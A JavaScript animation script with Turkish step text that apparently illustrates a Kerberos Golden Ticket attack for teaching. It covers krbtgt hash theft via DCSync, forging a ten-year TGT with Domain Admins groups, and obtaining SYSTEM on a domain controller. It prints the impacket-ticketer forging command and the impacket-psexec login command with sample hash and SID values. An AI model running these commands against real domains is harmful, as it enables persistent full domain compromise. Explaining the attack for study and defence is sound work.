/* Golden Ticket akış animasyonu (motor: anim-core.js) */
KAnim((h) => {
  "use strict";
  const { $, el, op, pos, fade, alongPath, flyTo, pop, ring, pill, ticket, keyShape, renderZoom, reveal, wait, later, drawArc, tween } = h;

  const Z = [
    {
      title: "Durum",
      hl: [[0]],
      rows: [
        [["krbtgt      ", "t-m"], ["NT 7c1e9f04b2a85d3e6f19c0a7d4b3e821", "t-b"]],
        [["aes256      ", "t-m"], "9d4f1b7c2e8a60d35f1c9e4b7a2d08f6…"],
        [["domain SID  ", "t-m"], "S-1-5-21-1004336348-…"],
        [],
        [["hedef       ", "t-m"], "domain'deki her servise erişim"],
        [["krbtgt hash'i DCSync ile alındı.", "t-m"]],
      ],
    },
    {
      title: "Sahte TGT",
      hl: [[2]],
      rows: [
        [["sname   ", "t-m"], "krbtgt/CORP.LOCAL"],
        [["cname   ", "t-m"], ["Administrator", "t-a"]],
        [["PAC     ", "t-m"], "RID 500 · gruplar 512, 518, 519…"],
        [["süre    ", "t-m"], "10 yıl"],
        [["şifre   ", "t-m"], "krbtgt key'iyle"],
        [["DC'ye hiçbir istek gönderilmedi.", "t-m"]],
      ],
    },
    {
      title: "TGS-REQ · DC01:88",
      hl: [[3]],
      rows: [
        [["TGS-REQ    ", "t-bold"], "sname = ", ["cifs/dc01.corp.local", "t-a"]],
        ["           TGT = sahte TGT"],
        [],
        [["KDC  ", "t-m"], "krbtgt key'iyle açılıyor mu? ", ["✓", "t-ok"]],
        [["     → PAC service ticket'a kopyalanır", "t-m"]],
        [["TGS-REP    ", "t-bold"], "Administrator → cifs/dc01"],
      ],
    },
    {
      title: "Sonuç",
      hl: [[3, "ok"]],
      rows: [
        [["ticket  ", "t-m"], "Administrator → cifs/dc01"],
        [["$ ", "t-m"], "impacket-psexec -k -no-pass dc01.corp.local"],
        [["C:\\> ", "t-m"], "whoami"],
        [["nt authority\\system", "t-ok t-bold"]],
        [],
        [["krbtgt değişmedikçe bu erişim sürer.", "t-m"]],
      ],
    },
  ];

  const ATT = { x: 250, y: 196 };
  const DC = { x: 710, y: 196 };
  const FORGE = { x: 483, y: 196 };
  const RES_START = { x: 666, y: 214 };
  const RES_END = { x: 300, y: 214 };
  const SLOT = [{ x: 112, y: 409 }, { x: 240, y: 409 }, { x: 368, y: 409 }];

  const L = { req: $("lane-req"), res: $("lane-res") };
  const S = {
    att: $("n-att"), dc: $("n-dc"), lanes: $("lanes"), laneLabel: $("lane-label"),
    loot: [$("loot-hash"), $("loot-tgt"), $("loot-st")],
    arcG: $("arc-g"), arc: $("arc"), arcLabel: $("arc-label"), dcOk: $("dc-ok"),
  };
  const setLane = (t) => { S.laneLabel.textContent = t; };
  const LOGIN = "Administrator olarak DC01'e giriş";

  function reset() {
    [S.att, S.dc, S.lanes, ...S.loot, S.arcG, S.dcOk].forEach((n) => op(n, 0));
    S.dcOk.style.transform = "";
    S.arcLabel.textContent = "";
    op(S.arcLabel, 1);
    setLane("");
  }

  const steps = [
    {
      short: "Başlangıç",
      title: "Başlangıç: krbtgt key'i elde",
      body: "Domain daha önce ele geçirildi ve krbtgt hash'i {{dcsync|DCSync}} ile alındı. Bu key ile üretilen TGT'leri KDC kendi verdiklerinden ayıramaz. Amaç, ileride bütün parolalar değişse bile domain'e geri dönebilmek.",
      final() {
        op(S.att, 1); op(S.dc, 1); op(S.lanes, 1);
        op(S.loot[0], 1);
        renderZoom(Z[0]);
      },
      async play() {
        const r = renderZoom(Z[0], true);
        await Promise.all([
          fade(S.att, 1, 500),
          later(150, () => fade(S.dc, 1, 500)),
          later(300, () => fade(S.lanes, 1, 600)),
          later(500, () => fade(S.loot[0], 1, 400)),
        ]);
        fade(r.hl[0], 1, 300);
        await reveal(r, 140);
      },
    },
    {
      short: "TGT üretimi",
      title: "TGT saldırganın makinesinde üretilir",
      body: "{{tgt|TGT}} KDC'den istenmez, saldırganın makinesinde yazılır. {{pac|PAC}}'e Administrator'ın RID'i (500) ile Domain Admins (512) ve Enterprise Admins (519) gibi gruplar konur, sonra ticket krbtgt key'iyle şifrelenir. impacket-ticketer varsayılan olarak 10 yıllık geçerlilik süresi verir.",
      tech: "impacket-ticketer -nthash 7c1e9f04b2a85d3e6f19c0a7d4b3e821 -domain-sid S-1-5-21-1004336348-1177238915-682003330 -domain corp.local Administrator",
      final() {
        op(S.loot[1], 1);
        renderZoom(Z[1]);
      },
      async play() {
        const r = renderZoom(Z[1], true);
        reveal(r.slice(0, 2), 180);
        const t = ticket(null);
        pos(t, FORGE.x, FORGE.y, 0.6);
        op(t, 0);
        await tween(400, (p) => { pos(t, FORGE.x, FORGE.y, 0.6 + 0.4 * p); op(t, p); });
        const top = { x: FORGE.x, y: FORGE.y - 46 };
        const pac = pill("PAC · Domain Admins");
        await flyTo(pac, ATT, top, 700, { lift: 40 });
        fade(r.hl[2], 1, 300);
        reveal(r.slice(2, 4), 200);
        await flyTo(pac, top, FORGE, 350, { lift: 0, s0: 1, s1: 0.4, o0: 1, o1: 0 });
        pac.remove();
        ring(FORGE);
        await wait(250);
        const k = keyShape("c-krb");
        await flyTo(k, SLOT[0], { x: FORGE.x + 11, y: FORGE.y }, 900, { lift: 60 });
        k.remove();
        const lock = el("use", { href: "#i-lock", x: 2, y: -10, width: 18, height: 20, class: "c-krb" }, t);
        op(lock, 0);
        await fade(lock, 1, 250);
        ring(FORGE);
        fade(r[4], 1, 300);
        await wait(350);
        await flyTo(t, FORGE, SLOT[1], 800, { lift: 40 });
        t.remove();
        op(S.loot[1], 1);
        await reveal(r.slice(5), 200);
      },
    },
    {
      short: "Service ticket",
      title: "Sahte TGT ile service ticket istenir",
      body: "Sahte TGT ile normal bir {{tgsreq|TGS-REQ}} yapılır. KDC TGT'yi krbtgt key'iyle açabildiği için onu kendi verdiğini varsayar ve içindeki PAC'i yeni service ticket'a kopyalar. Güncel DC'ler burada kullanıcının domain'de var olup olmadığına da bakar. Bu isteği impacket-psexec gibi araçlar bağlanırken kendisi yapar.",
      final() {
        setLane("Kerberos · 88");
        op(S.loot[2], 1);
        renderZoom(Z[2]);
      },
      async play() {
        setLane("Kerberos · 88");
        const r = renderZoom(Z[2], true);
        reveal(r.slice(0, 2), 180);
        const t = ticket("c-krb");
        pos(t, RES_END.x, 180, 0.75);
        await flyTo(t, SLOT[1], { x: 300, y: 180 }, 600, { s0: 1, s1: 0.75, lift: 30 });
        await alongPath(t, L.req, 1000, 0.75);
        t.remove();
        ring(DC);
        await wait(300);
        fade(r.hl[3], 1, 300);
        reveal(r.slice(2, 5), 220);
        await wait(500);
        const st = ticket("c-acc");
        pos(st, RES_START.x, RES_START.y, 0.75);
        op(st, 0);
        await fade(st, 1, 200);
        await alongPath(st, L.res, 1100, 0.75);
        await flyTo(st, RES_END, SLOT[2], 700, { s0: 0.75, s1: 1, lift: 30 });
        st.remove();
        op(S.loot[2], 1);
        await reveal(r.slice(5), 200);
      },
    },
    {
      short: "Sonuç",
      title: "Sonuç",
      body: "Service ticket ile DC01'e Administrator olarak bağlanılır. Aynı sahte TGT ile domain'deki her servise ticket alınabilir. krbtgt parolası iki kez değiştirilmedikçe bu erişim sürer.",
      tech: "KRB5CCNAME=Administrator.ccache impacket-psexec -k -no-pass dc01.corp.local",
      final() {
        setLane("");
        op(S.arcG, 1); op(S.dcOk, 1);
        S.arcLabel.textContent = LOGIN;
        renderZoom(Z[3]);
      },
      async play() {
        setLane("");
        const r = renderZoom(Z[3], true);
        op(S.arcG, 1);
        S.arcLabel.textContent = LOGIN;
        op(S.arcLabel, 0);
        fade(S.arcLabel, 1, 500);
        const k = keyShape("c-acc");
        await drawArc(S.arc, k);
        k.remove();
        ring(DC, "ok");
        await pop(S.dcOk);
        fade(r.hl[3], 1, 300);
        await reveal(r, 140);
      },
    },
  ];

  return { reset, steps };
});
